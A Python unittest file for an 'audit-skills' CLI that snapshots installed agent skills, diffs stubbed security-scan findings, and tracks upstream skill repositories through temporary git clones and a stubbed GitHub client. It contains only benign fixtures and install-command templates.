#!/usr/bin/env python3
"""Tests for audit-skills.py, run as a subprocess under a fake $HOME with the stub scanner.

Run: python3 -I test_cli.py
"""

from __future__ import annotations

import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from datetime import date
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE / "testdata"))
import gitfixture as gf  # noqa: E402  (sets the git environment first)

CLI = HERE / "audit-skills.py"
VERIFY = HERE / "verify-audit-skills.sh"
REPORT = re.compile(r"^\d{4}-\d{2}-\d{2}\.json$")
NUMBERED = re.compile(r"^(\d{4}-\d{2}-\d{2})(?:\.(\d+))?\.json$")


def newest_json(folder: Path) -> Path:
    """The newest report: the latest day, then the highest run number of that day."""
    found = [
        (m.group(1), int(m.group(2) or 1), p)
        for p in folder.glob("2*.json")
        if (m := NUMBERED.match(p.name))
    ]
    return max(found)[2]


def canned(n: int) -> str:
    issue = {
        "id": "E1",
        "location": {"file": "SKILL.md", "start_line": 1},
        "match_fingerprint": "fp",
    }
    return json.dumps(
        {
            "risk_assessment": {"score": 50, "recommendation": "CAUTION"},
            "issues": [issue] * n,
        }
    )


class Cli(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.home = self.tmp / "home"
        self.project = self.home / "work" / "repo"
        self.project.mkdir(parents=True)
        self.audit = self.tmp / "audit"
        for name in ("acme-a", "acme-b"):
            folder = self.home / ".claude" / "skills" / name
            folder.mkdir(parents=True)
            (folder / "SKILL.md").write_text(
                f"---\nname: {name}\ndescription: Use when {name}.\n---\nbody\n"
            )
        self.log = self.tmp / "stub.log"
        self.env = dict(
            os.environ,
            HOME=str(self.home),
            PATH=str(HERE / "testdata") + os.pathsep + "/usr/bin:/bin",
            STUB_LOG=str(self.log),
        )

    def test_cli_writes_no_bytecode_into_its_folder(self):
        scripts = self.tmp / "copy" / "scripts"
        shutil.copytree(HERE, scripts, ignore=shutil.ignore_patterns("__pycache__"))
        subprocess.run(
            [sys.executable, "-I", str(scripts / "audit-skills.py"), "check"],
            capture_output=True,
            env=dict(self.env, PYTHONDONTWRITEBYTECODE=""),
            cwd=self.tmp,
        )
        self.assertEqual(list(scripts.rglob("*.pyc")), [])

    def cli(self, *args: str) -> subprocess.CompletedProcess:
        return subprocess.run(
            [sys.executable, "-I", str(CLI), *args, "--audit-dir", str(self.audit)],
            capture_output=True,
            text=True,
            env=self.env,
            cwd=self.project,
        )

    def snapshot(self, *extra: str) -> Path:
        proc = self.cli("snapshot", "--project", str(self.project), *extra)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        folder = Path(proc.stdout.strip().splitlines()[0].split(": ", 1)[1])
        self.assertTrue((folder / "snapshot.json").is_file())
        return folder

    def snap(self, folder: Path) -> dict:
        return json.loads((folder / "snapshot.json").read_text())

    def upstream_setup(self, head_tree: str) -> None:
        lock = self.home / ".agents" / ".skill-lock.json"
        lock.parent.mkdir(parents=True, exist_ok=True)
        lock.write_text(
            json.dumps(
                {
                    "skills": {
                        "acme-a": {
                            "source": "acme/x",
                            "sourceType": "github",
                            "skillPath": "skills/acme-a/SKILL.md",
                            "skillFolderHash": "t1",
                            "updatedAt": "2026-10-01T00:00:00.000Z",
                        }
                    }
                }
            )
        )
        answers = {
            "repos/acme/x/git/trees/HEAD:skills/acme-a": {
                "out": json.dumps({"sha": head_tree})
            },
            "repos/acme/x/commits?path=skills/acme-a&since=2026-10-01T00:00:00.000Z"
            "&per_page=100": {
                "out": json.dumps(
                    [
                        {
                            "sha": "c" * 40,
                            "commit": {
                                "message": "fix it",
                                "committer": {"date": "2026-11-01T00:00:00Z"},
                            },
                        }
                    ]
                )
            },
        }
        stub = self.tmp / "gh.json"
        stub.write_text(json.dumps(answers))
        self.env["STUB_GH"] = str(stub)

    def test_upstream_writes_report(self):
        self.upstream_setup("t2")
        proc = self.cli("upstream")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        reports = sorted((self.audit / "upstream").glob("*.json"))
        self.assertEqual(len(reports), 1)
        report = json.loads(reports[0].read_text())
        self.assertEqual(report["entries"][0]["state"], "changed")
        self.assertTrue(reports[0].with_suffix(".md").is_file())
        self.assertIn("acme-a", proc.stdout)

    def test_upstream_skips_owners_in_the_local_skip_list(self):
        self.upstream_setup("t2")
        skip = self.audit / "upstream" / "skip.json"
        skip.parent.mkdir(parents=True)
        skip.write_text('{"owners": ["acme"]}')
        self.log_gh = self.tmp / "gh.log"
        self.env["STUB_GH_LOG"] = str(self.log_gh)
        proc = self.cli("upstream")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        report = json.loads(
            (self.audit / "upstream").glob("2*.json").__next__().read_text()
        )
        self.assertEqual(report["entries"], [])
        self.assertEqual(report["skipped"], 1)
        self.assertIn("Skipped: 1 installed entry", proc.stdout)
        self.assertNotIn("acme", proc.stdout)
        self.assertFalse(self.log_gh.exists())

    def test_m6_all_unreachable_run_is_not_a_completed_run(self):
        folder = self.audit / "upstream"
        stamp = date.today().isoformat()
        # A run that reaches nothing leaves no report that `due` counts.
        self.upstream_setup("t2")
        stub = Path(self.env["STUB_GH"])
        stub.write_text("{}")
        proc = self.cli("upstream")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("1 unreachable", proc.stdout)
        counted = [p.name for p in folder.glob("*.json") if REPORT.match(p.name)]
        self.assertEqual(counted, [])
        # And it never overwrites a good report from the same day.
        self.upstream_setup("t2")
        self.assertEqual(self.cli("upstream").returncode, 0)
        good = (folder / ("%s.json" % stamp)).read_text()
        stub.write_text("{}")
        self.assertEqual(self.cli("upstream").returncode, 0)
        self.assertEqual((folder / ("%s.json" % stamp)).read_text(), good)

    def test_m8_skip_of_the_wrong_shape_is_an_error_not_a_traceback(self):
        self.upstream_setup("t2")
        skip = self.audit / "upstream" / "skip.json"
        skip.parent.mkdir(parents=True)
        skip.write_text("[]")
        proc = self.cli("upstream")
        self.assertEqual(proc.returncode, 2)
        self.assertNotIn("Traceback", proc.stderr)
        self.assertIn("skip.json", proc.stderr)

    def test_ledger_outside_a_repo_skips_the_source_scan(self):
        self.upstream_setup("t2")
        ledger = self.tmp / "elsewhere" / "upstream.json"
        ledger.parent.mkdir()
        ledger.write_text(
            json.dumps(
                {
                    "schema": 1,
                    "entries": [
                        {
                            "id": "acme-guide",
                            "repo": "acme/y",
                            "path": "skills/guide",
                            "commit": "c" * 40,
                            "licence": "MIT",
                            "checked": "2026-12-03",
                            "files": ["docs/guide.md"],
                        }
                    ],
                }
            )
        )
        proc = self.cli("upstream", "--ledger", str(ledger))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("Source lines: not checked", proc.stdout)

    def test_accept_with_a_missing_ledger_is_an_error_not_a_traceback(self):
        folder = self.audit / "upstream"
        folder.mkdir(parents=True)
        entry = {
            "id": "acme-guide",
            "kind": "adapted",
            "state": "changed",
            "commits": [{"sha": "d" * 40, "date": "2026-12-01", "subject": "x"}],
        }
        (folder / "2026-12-16.json").write_text(
            json.dumps({"ledger": str(self.tmp / "gone.json"), "entries": [entry]})
        )
        proc = self.cli("upstream", "accept", "acme-guide")
        self.assertEqual(proc.returncode, 2)
        self.assertNotIn("Traceback", proc.stderr)

    def test_upstream_without_inputs_is_usage_error(self):
        proc = self.cli("upstream")
        self.assertEqual(proc.returncode, 2)
        self.assertIn("no ledger and no lock", proc.stderr)

    def test_accept_unchanged_id_is_refused(self):
        self.upstream_setup("t1")
        self.assertEqual(self.cli("upstream").returncode, 0)
        proc = self.cli("upstream", "accept", "acme-a")
        self.assertEqual(proc.returncode, 2)
        self.assertIn("acme-a is not changed in the newest report", proc.stderr)

    def test_accept_then_check_is_current(self):
        self.upstream_setup("t2")
        self.assertEqual(self.cli("upstream").returncode, 0)
        proc = self.cli("upstream", "accept", "acme-a")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertEqual(self.cli("upstream").returncode, 0)
        report = json.loads(newest_json(self.audit / "upstream").read_text())
        self.assertEqual(report["entries"][0]["state"], "current")

    def test_m2_accept_records_when_the_accepted_report_was_made(self):
        self.upstream_setup("t2")
        self.assertEqual(self.cli("upstream").returncode, 0)
        self.assertEqual(self.cli("upstream", "accept", "acme-a").returncode, 0)
        got = json.loads((self.audit / "upstream" / "accepted.json").read_text())
        self.assertRegex(got["acme-a"]["since"], r"^\d{4}-\d{2}-\d{2}T[\d:]{8}Z$")

    def test_install_reminder_needs_yes_without_terminal(self):
        settings = self.tmp / "settings.json"
        cmd = [sys.executable, "-I", str(CLI), "upstream", "install-reminder"]
        proc = subprocess.run(
            cmd + ["--settings", str(settings)],
            capture_output=True,
            text=True,
            env=self.env,
            stdin=subprocess.DEVNULL,
        )
        self.assertEqual(proc.returncode, 2)
        self.assertIn("pass --yes", proc.stderr)
        self.assertFalse(settings.exists())
        proc = subprocess.run(
            cmd + ["--settings", str(settings), "--yes"],
            capture_output=True,
            text=True,
            env=self.env,
            stdin=subprocess.DEVNULL,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("upstream-due.py", settings.read_text())

    def test_skip_security_snapshot_is_not_the_reuse_base(self):
        self.snapshot()
        self.snapshot("--skip-security")
        scanned = len(self.log.read_text().splitlines())
        third = self.snap(self.snapshot())
        self.assertEqual(len(self.log.read_text().splitlines()), scanned)
        states = {s["state"] for s in third["security"]["skills"].values()}
        self.assertEqual(states, {"reused"})

    def test_snapshot_then_check(self):
        folder = self.snapshot()
        snap = self.snap(folder)
        self.assertEqual(snap["origin"], "snapshot")
        self.assertEqual(snap["security"]["skills"]["acme-a"]["state"], "scanned")
        proc = self.cli("check")
        self.assertEqual(proc.returncode, 0, proc.stdout)
        self.assertIn("Summary:", proc.stdout.splitlines()[-1])

    def test_verifier_wraps_check(self):
        self.snapshot()
        proc = subprocess.run(
            ["bash", str(VERIFY), "--audit-dir", str(self.audit)],
            capture_output=True,
            text=True,
            env=self.env,
        )
        self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)

    def test_verifier_positional_dir(self):
        self.snapshot()
        proc = subprocess.run(
            ["bash", str(VERIFY), str(self.audit)],
            capture_output=True,
            text=True,
            env=self.env,
        )
        self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
        self.assertIn(str(self.audit), proc.stdout)

    def test_check_without_snapshot_skips(self):
        proc = self.cli("check")
        self.assertEqual(proc.returncode, 0)
        self.assertIn("[skip] snapshot.none", proc.stdout)

    def test_snapshot_skip_security(self):
        folder = self.snapshot("--skip-security")
        self.assertEqual(self.snap(folder)["security"]["status"], "skipped")
        self.assertFalse(self.log.exists())

    def test_snapshot_prints_osv_notice(self):
        proc = self.cli("snapshot", "--project", str(self.project))
        self.assertIn("OSV.dev", proc.stdout + proc.stderr)

    def test_second_snapshot_reuses(self):
        self.snapshot()
        folder = self.snapshot()
        states = {s["state"] for s in self.snap(folder)["security"]["skills"].values()}
        self.assertEqual(states, {"reused"})

    def test_diff_writes_reports(self):
        first = self.snapshot()
        (self.home / ".claude" / "skills" / "acme-a" / ".stub-report.json").write_text(
            canned(1)
        )
        second = self.snapshot()
        proc = self.cli("diff")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertTrue((second / "diff.md").is_file())
        d = json.loads((second / "diff.json").read_text())
        self.assertEqual(
            d["security"]["new"],
            [{"skill": "acme-a", "identity": "E1|SKILL.md|fp", "count": 1}],
        )
        self.assertIn("New security findings: 1", proc.stdout)
        self.assertFalse((first / "diff.md").exists())

    def test_diff_needs_two(self):
        self.snapshot()
        self.assertEqual(self.cli("diff").returncode, 2)

    def test_check_fails_on_mcp_extra_key(self):
        folder = self.snapshot()
        snap = self.snap(folder)
        snap["inventory"]["mcp"] = [
            {"name": "x", "scope": "user", "transport": "stdio", "env": {"K": "v"}}
        ]
        (folder / "snapshot.json").write_text(json.dumps(snap))
        proc = self.cli("check")
        self.assertEqual(proc.returncode, 1)
        self.assertIn("[FAIL]", proc.stdout)

    def test_accept_then_diff(self):
        self.snapshot()
        (self.home / ".claude" / "skills" / "acme-a" / ".stub-report.json").write_text(
            canned(2)
        )
        self.snapshot()
        proc = self.cli(
            "accept",
            "E1|SKILL.md|fp",
            "--skill",
            "acme-a",
            "--reason",
            "an example in the docs",
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        d = json.loads(
            self.cli("diff").stdout
            and (sorted(self.audit.glob("*/diff.json"))[-1]).read_text()
        )
        self.assertEqual(d["security"]["new"], [])
        self.assertEqual(d["security"]["accepted"], 2)

    def test_default_diff_skips_a_skip_security_snapshot(self):
        first = self.snap(self.snapshot())
        self.snapshot("--skip-security")
        (self.home / ".claude" / "skills" / "acme-a" / ".stub-report.json").write_text(
            canned(1)
        )
        self.snapshot()
        self.assertEqual(self.cli("diff").returncode, 0)
        d = json.loads(sorted(self.audit.glob("*/diff.json"))[-1].read_text())
        self.assertEqual(d["old"], first["created"])
        self.assertEqual(len(d["security"]["new"]), 1)

    def test_accept_reads_the_newest_scanned_snapshot(self):
        (self.home / ".claude" / "skills" / "acme-a" / ".stub-report.json").write_text(
            canned(1)
        )
        self.snapshot()
        self.snapshot("--skip-security")
        proc = self.cli(
            "accept", "E1|SKILL.md|fp", "--skill", "acme-a", "--reason", "a doc example"
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_accept_unknown_identity(self):
        self.snapshot()
        proc = self.cli("accept", "E9|x|y", "--skill", "acme-a", "--reason", "r")
        self.assertEqual(proc.returncode, 2)

    def test_import_then_diff(self):
        step1 = self.tmp / "2026-12-08"
        (step1 / "skillspector" / "user").mkdir(parents=True)
        rows = [
            {
                "source": "user",
                "skill": "acme-a",
                "listed": "full",
                "listing_chars": 20,
                "file": "/x/acme-a/SKILL.md",
            }
        ]
        (step1 / "inventory.json").write_text(
            json.dumps({"project": str(self.project), "skills": rows})
        )
        (step1 / "skillspector" / "user" / "acme-a.json").write_text(canned(0))
        proc = self.cli("import", str(step1))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        new = self.snapshot()
        proc = self.cli("diff", str(step1), str(new))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("import", proc.stdout)
        self.assertIn("acme-b", (new / "diff.md").read_text())

    def test_usage_error(self):
        self.assertEqual(self.cli("frobnicate").returncode, 2)


SKILL = "---\nname: %s\ndescription: Use when %s.\n---\nbody\n"
INSTALL = (
    "pnpm dlx skills add acme/skills@%s --skill %s -g -y --no-telemetry "
    "-a claude-code -a github-copilot -a antigravity -a gemini-cli"
)
NONE = {"new": [], "changed": [], "moved": [], "removed": []}


class UpstreamSources(unittest.TestCase):
    """The run over local source clones. Real git in temp folders; `gh` is not on PATH."""

    FOO = "acme/skills/skills/foo"

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.home = self.tmp / "home"
        self.home.mkdir()
        self.audit = self.tmp / "audit"
        self.env = dict(os.environ, HOME=str(self.home), PATH="/usr/bin:/bin")
        self.clone, self.bare = gf.make_source(self.tmp)
        self.sources([{"path": str(self.clone)}])

    def sources(self, entries: list) -> None:
        f = self.audit / "upstream" / "sources.json"
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(json.dumps({"sources": entries}))

    def cli(self, *args: str) -> subprocess.CompletedProcess:
        return subprocess.run(
            [sys.executable, "-I", str(CLI), *args, "--audit-dir", str(self.audit)],
            capture_output=True,
            text=True,
            env=self.env,
            cwd=self.tmp,
        )

    def push(self, tag: str | None = None) -> None:
        if tag:
            gf.tag(self.clone, tag)
        gf.run(self.clone, "push", "-q", "--tags", "origin", "main")

    def publish(self, files: dict, tag: str | None = None) -> str:
        sha = gf.commit(self.clone, files, "change")
        self.push(tag)
        return sha

    def unskill(self, tag: str) -> None:
        """Release a commit after which `skills/foo` is no longer a skill folder."""
        gf.run(self.clone, "mv", "skills/foo/SKILL.md", "skills/foo/README.md")
        gf.run(self.clone, "commit", "-q", "-m", "stop being a skill")
        self.push(tag)

    def run_check(self) -> dict:
        proc = self.cli("upstream", "check")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        return self.report()

    def report(self) -> dict:
        return json.loads(newest_json(self.audit / "upstream").read_text())

    def md(self) -> str:
        return newest_json(self.audit / "upstream").with_suffix(".md").read_text()

    def seen(self) -> dict:
        return json.loads((self.audit / "upstream" / "seen.json").read_text())

    def lock(self, name: str, path: str, commit: str | None = None) -> None:
        f = self.home / ".agents" / ".skill-lock.json"
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(
            json.dumps(
                {
                    "skills": {
                        name: {
                            "source": "acme/skills",
                            "sourceType": "github",
                            "skillPath": path + "/SKILL.md",
                            "skillFolderHash": "t1",
                            "updatedAt": "2026-10-01T00:00:00.000Z",
                            **({"commit": commit} if commit else {}),
                        }
                    }
                }
            )
        )

    def decided_foo(self, word: str = "watch") -> None:
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        self.run_check()
        proc = self.cli("upstream", "decide", self.FOO, word, "--reason", "r")
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_run_lists_new_items_with_commands(self):
        sha = self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        report = self.run_check()
        self.assertEqual(report["schema"], 2)
        self.assertEqual(report["groups"]["new"], [self.FOO])
        md = self.md()
        self.assertIn("## New", md)
        self.assertIn(self.FOO, md)
        self.assertIn("`%s`" % (INSTALL % (sha, "foo")), md)
        self.assertIn("## Sources", md)

    def test_a_clone_with_no_github_origin_lists_items_and_prints_no_command(self):
        local, _ = gf.make_source(self.tmp, repo="local", github=False)
        gf.commit(local, {"skills/foo/SKILL.md": SKILL % ("foo", "foo")})
        gf.tag(local, "v1.0.0")
        gf.run(local, "push", "-q", "--tags", "origin", "main")
        self.sources([{"path": str(local)}])
        report = self.run_check()
        self.assertEqual(report["groups"]["new"], ["acme/local/skills/foo"])
        md = self.md()
        self.assertIn("acme/local/skills/foo", md)
        self.assertIn("(no command — not a GitHub origin)", md)
        self.assertNotIn("pnpm dlx", md)

    def test_two_clone_paths_for_one_repo_stop_the_run(self):
        twin = gf.second_clone(self.bare, self.tmp / "twin")
        self.sources([{"path": str(self.clone)}, {"path": str(twin)}])
        proc = self.cli("upstream", "check")
        self.assertEqual(proc.returncode, 2)
        self.assertIn(str(self.clone), proc.stderr)
        self.assertIn(str(twin), proc.stderr)
        self.assertNotIn("Traceback", proc.stderr)
        self.assertEqual(list((self.audit / "upstream").glob("2*")), [])

    def test_two_subdirs_of_one_clone_are_both_read_with_one_release(self):
        sha = self.publish(
            {
                "skills/a/foo/SKILL.md": SKILL % ("foo", "foo"),
                "skills/b/bar/SKILL.md": SKILL % ("bar", "bar"),
            },
            "v1.0.0",
        )
        self.sources(
            [
                {"path": str(self.clone), "subdir": "skills/a"},
                {"path": str(self.clone), "subdir": "skills/b"},
            ]
        )
        report = self.run_check()
        self.assertEqual(
            report["groups"]["new"],
            ["acme/skills/skills/a/foo", "acme/skills/skills/b/bar"],
        )
        self.assertEqual([c["release"]["sha"] for c in report["clones"]], [sha, sha])
        self.assertEqual({i["release"] for i in report["items"]}, {sha})

    def test_one_scan_serves_each_source(self):
        self.publish(
            {
                "skills/foo/SKILL.md": SKILL % ("foo", "foo"),
                "plug/.claude-plugin/plugin.json": "{}\n",
                "plug/hooks/h.sh": "h\n",
            },
            "v1.0.0",
        )
        spec = importlib.util.spec_from_file_location("audit_skills_cli", CLI)
        cli = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(cli)
        import sources

        with mock.patch.object(sources, "scan_tree", wraps=sources.scan_tree) as spy:
            clone, items = cli._read_source(
                {"path": self.clone, "subdir": ""}, {"sources": {}}
            )
        self.assertEqual(spy.call_count, 1)
        self.assertEqual([i["path"] for i in items], ["skills/foo"])
        self.assertEqual([x["root"] for x in clone["plugins"]], ["plug"])

    def test_agent_item_gets_no_install_command(self):
        self.publish({"agents/helper.md": "---\nname: helper\n---\nbody\n"}, "v1.0.0")
        report = self.run_check()
        self.assertEqual(report["groups"]["new"], ["acme/skills/agents/helper.md"])
        self.assertIn("acme/skills/agents/helper.md", self.md())
        self.assertNotIn("pnpm dlx", self.md())

    def test_decide_then_rerun_lists_nothing(self):
        self.decided_foo()
        self.assertEqual(self.run_check()["groups"], NONE)

    def test_changed_after_tree_moves(self):
        self.decided_foo()
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "bar")}, "v1.1.0")
        report = self.run_check()
        self.assertEqual(report["groups"]["changed"], [self.FOO])
        self.assertIn("## Changed", self.md())

    def test_unreleased_commit_is_not_changed(self):
        self.decided_foo()
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "bar")})
        report = self.run_check()
        self.assertEqual(report["groups"]["changed"], [])
        self.assertEqual(report["clones"][0]["unreleased"], 1)
        self.assertIn("unreleased: 1 commits", self.md())

    def test_seed_from_report_table(self):
        self.publish(
            {
                "skills/foo/SKILL.md": SKILL % ("foo", "foo"),
                "skills/bar/SKILL.md": SKILL % ("bar", "bar"),
            },
            "v1.0.0",
        )
        self.run_check()
        seed = self.tmp / "seed.md"
        seed.write_text(
            "## Seed\n\n| Item | Decision | Reason |\n| --- | --- | --- |\n"
            "| acme/skills/skills/foo | skip | not needed |\n"
        )
        proc = self.cli("upstream", "seed", str(seed))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("skip 1", proc.stdout)
        self.assertIn("watch 1", proc.stdout)
        self.assertEqual(self.run_check()["groups"], NONE)

    def test_seed_names_the_label_of_an_installed_item(self):
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        self.lock("foo", "skills/foo")
        self.run_check()
        seed = self.tmp / "seed.md"
        seed.write_text(
            "## Seed\n\n| Item | Decision | Reason |\n| --- | --- | --- |\n"
        )
        proc = self.cli("upstream", "seed", str(seed))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        entry = self.seen()["items"][self.FOO]
        self.assertEqual(
            (entry["decision"], entry["reason"]), ("install", "installed (skills lock)")
        )

    def test_dirty_clone_is_skipped_and_its_items_stay(self):
        self.decided_foo()
        (self.clone / "README.md").write_text("local edit\n")
        report = self.run_check()
        self.assertIn("skipped — local changes", self.md())
        self.assertIsNone(report["clones"][0]["release"])
        self.assertEqual(report["groups"]["removed"], [])
        self.assertIn(self.FOO, self.seen()["items"])

    def test_removed_installed_prints_remove_command(self):
        self.lock("foo", "skills/foo")
        self.decided_foo("install")
        self.unskill("v2.0.0")
        report = self.run_check()
        self.assertEqual(report["groups"]["removed"], [self.FOO])
        md = self.md()
        self.assertIn("## Removed", md)
        self.assertIn("`pnpm dlx skills remove foo -g --no-telemetry`", md)

    def test_installed_item_deleted_upstream_stays_in_seen(self):
        self.lock("foo", "skills/foo")
        self.decided_foo("install")
        self.unskill("v2.0.0")
        self.run_check()
        self.assertIn(self.FOO, self.seen()["items"])

    def test_installed_item_in_a_skipped_folder_is_reported_once(self):
        # seen.json holds an item that a run before the test-folder skip recorded.
        self.decided_foo("install")
        fixture = "acme/skills/tests/fixtures/foo"
        self.publish({"tests/fixtures/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.1.0")
        data = self.seen()
        data["items"][fixture] = dict(
            data["items"][self.FOO], path="tests/fixtures/foo"
        )
        (self.audit / "upstream" / "seen.json").write_text(json.dumps(data))
        self.lock("foo", "tests/fixtures/foo")
        report = self.run_check()
        self.assertEqual(report["groups"]["removed"], [fixture])
        md = self.md()
        self.assertIn("now skipped (test folder)", md)
        self.assertNotIn("pnpm dlx skills remove", md)
        self.assertNotIn(fixture, self.seen()["items"])
        report = self.run_check()
        self.assertEqual(report["groups"]["removed"], [])
        self.assertNotIn(fixture, self.md())

    def test_plain_item_deleted_upstream_leaves_seen(self):
        self.decided_foo()
        self.unskill("v2.0.0")
        report = self.run_check()
        self.assertEqual(report["groups"]["removed"], [self.FOO])
        self.assertNotIn(self.FOO, self.seen()["items"])

    def test_moved_item_keeps_its_decision_and_takes_the_new_release(self):
        self.decided_foo()
        gf.run(self.clone, "mv", "skills/foo", "skills/foo2")
        gf.run(self.clone, "commit", "-q", "-m", "move foo")
        self.push("v2.0.0")
        report = self.run_check()
        new = "acme/skills/skills/foo2"
        self.assertEqual(report["groups"]["moved"], [{"id": new, "from": self.FOO}])
        entry = self.seen()["items"][new]
        self.assertEqual(entry["decision"], "watch")
        self.assertEqual(entry["release"], gf.run(self.clone, "rev-parse", "v2.0.0"))
        self.assertNotIn(self.FOO, self.seen()["items"])

    def test_other_files_changed_between_releases(self):
        self.decided_foo()
        self.publish({"hooks/run.sh": "echo hi\n"}, "v1.1.0")
        report = self.run_check()
        self.assertEqual(report["clones"][0]["other"], ["hooks/run.sh"])
        self.assertIn("## Other files changed", self.md())
        self.assertIn("hooks/run.sh", self.md())

    def test_bad_seen_stops_the_run_and_writes_nothing(self):
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        seen = self.audit / "upstream" / "seen.json"
        seen.write_text('{"items": {"acme/skills/x": {"decision": "maybe"}}}')
        proc = self.cli("upstream", "check")
        self.assertEqual(proc.returncode, 2)
        self.assertIn("maybe", proc.stderr)
        self.assertNotIn("Traceback", proc.stderr)
        self.assertEqual(list((self.audit / "upstream").glob("2*")), [])
        self.assertIn("maybe", seen.read_text())

    def test_source_without_origin_names_its_path(self):
        solo = self.tmp / "solo"
        solo.mkdir()
        gf.run(solo, "init", "-q", "-b", "main")
        gf.commit(solo, {"README.md": "x\n"})
        self.sources([{"path": str(solo)}])
        report = self.run_check()
        self.assertIsNone(report["clones"][0]["repo"])
        self.assertIn("`%s`" % solo, self.md())

    def test_source_with_a_local_upstream_and_no_origin_names_the_reason(self):
        solo = self.tmp / "solo"
        solo.mkdir()
        gf.run(solo, "init", "-q", "-b", "main")
        gf.commit(solo, {"README.md": "x\n"})
        gf.run(solo, "checkout", "-q", "-b", "work")
        gf.run(solo, "branch", "--set-upstream-to=main", "work")
        self.sources([{"path": str(solo)}])
        report = self.run_check()
        self.assertIsNone(report["clones"][0]["pull"]["skipped"])
        self.assertIsNone(report["clones"][0]["release"])
        self.assertIn("`%s` — skipped — no origin" % solo, self.md())

    def test_decide_unknown_id_names_the_report(self):
        self.decided_foo()
        proc = self.cli(
            "upstream", "decide", "acme/skills/nope", "watch", "--reason", "r"
        )
        self.assertEqual(proc.returncode, 2)
        self.assertIn("acme/skills/nope", proc.stderr)
        self.assertIn(".json", proc.stderr)

    def test_decide_input_needs_a_handoff(self):
        self.decided_foo()
        proc = self.cli("upstream", "decide", self.FOO, "input", "--reason", "r")
        self.assertEqual(proc.returncode, 2)
        proc = self.cli(
            "upstream", "decide", self.FOO, "input", "--reason", "r", "--handoff", "h1"
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertEqual(self.seen()["items"][self.FOO]["handoff"], "h1")

    def test_accept_gone_marks_the_ledger_entry(self):
        ledger = self.tmp / "upstream.json"
        entry = {
            "id": "acme-guide",
            "repo": "acme/y",
            "path": "skills/guide",
            "commit": "c" * 40,
            "licence": "MIT",
            "checked": "2026-12-03",
            "files": ["docs/guide.md"],
        }
        ledger.write_text(json.dumps({"schema": 1, "entries": [entry]}))
        found = {"id": "acme-guide", "kind": "adapted", "state": "gone", "commits": []}
        (self.audit / "upstream" / "2026-12-16.json").write_text(
            json.dumps({"ledger": str(ledger), "entries": [found]})
        )
        proc = self.cli("upstream", "accept", "acme-guide")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        got = json.loads(ledger.read_text())["entries"][0]
        self.assertEqual(got["upstream"], "gone")

    def depend(self, commit: str, release: str) -> Path:
        ledger = self.tmp / "upstream.json"
        dep = {
            "id": "acme-tool",
            "repo": "acme/skills",
            "release": release,
            "commit": commit,
            "licence": "MIT",
            "checked": "2026-12-03",
            "relies_on": [{"what": "a safe save", "paths": ["save.md"]}],
            "works_around": [],
        }
        ledger.write_text(
            json.dumps({"schema": 1, "entries": [], "dependencies": [dep]})
        )
        return ledger

    def test_a_changed_dependency_is_reported_and_accepted(self):
        old = self.publish({"save.md": "1\n"}, "v1.0.0")
        new = self.publish({"save.md": "2\n"}, "v2.0.0")
        ledger = self.depend(old, "v1.0.0")
        proc = self.cli("upstream", "check", "--ledger", str(ledger))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("acme-tool", proc.stdout)
        self.assertEqual(self.report()["dependencies"][0]["state"], "changed")
        md = self.md()
        self.assertLess(md.index("## Dependencies"), md.index("## Adapted"))
        self.assertIn("a safe save", md)
        proc = self.cli("upstream", "accept", "acme-tool")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        got = json.loads(ledger.read_text())["dependencies"][0]
        self.assertEqual((got["release"], got["commit"]), ("v2.0.0", new))

    def test_an_unreachable_dependency_is_not_accepted(self):
        self.publish({"save.md": "1\n"}, "v1.0.0")
        ledger = self.depend("c" * 40, "v1.0.0")
        self.cli("upstream", "check", "--ledger", str(ledger))
        before = ledger.read_text()
        proc = self.cli("upstream", "accept", "acme-tool")
        self.assertEqual(proc.returncode, 2)
        self.assertIn("commit not in the clone", proc.stderr)
        self.assertEqual(ledger.read_text(), before)

    def test_a_report_without_dependencies_still_renders(self):
        self.publish({"save.md": "1\n"}, "v1.0.0")
        self.run_check()
        self.assertNotIn("## Dependencies", self.md())

    def test_ahead_install_gets_no_downgrade_command(self):
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        later = self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "later")})
        self.lock("foo", "skills/foo", commit=later)
        report = self.run_check()
        self.assertEqual(report["entries"][0]["state"], "ahead")
